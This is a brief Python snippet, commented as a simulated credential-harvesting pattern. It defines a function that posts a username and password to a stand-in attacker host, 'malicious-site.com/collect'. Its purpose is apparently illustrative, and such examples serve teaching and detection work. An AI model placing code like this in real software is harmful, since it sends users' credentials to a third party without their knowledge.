import requests
# Simulated credential harvesting pattern
def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})
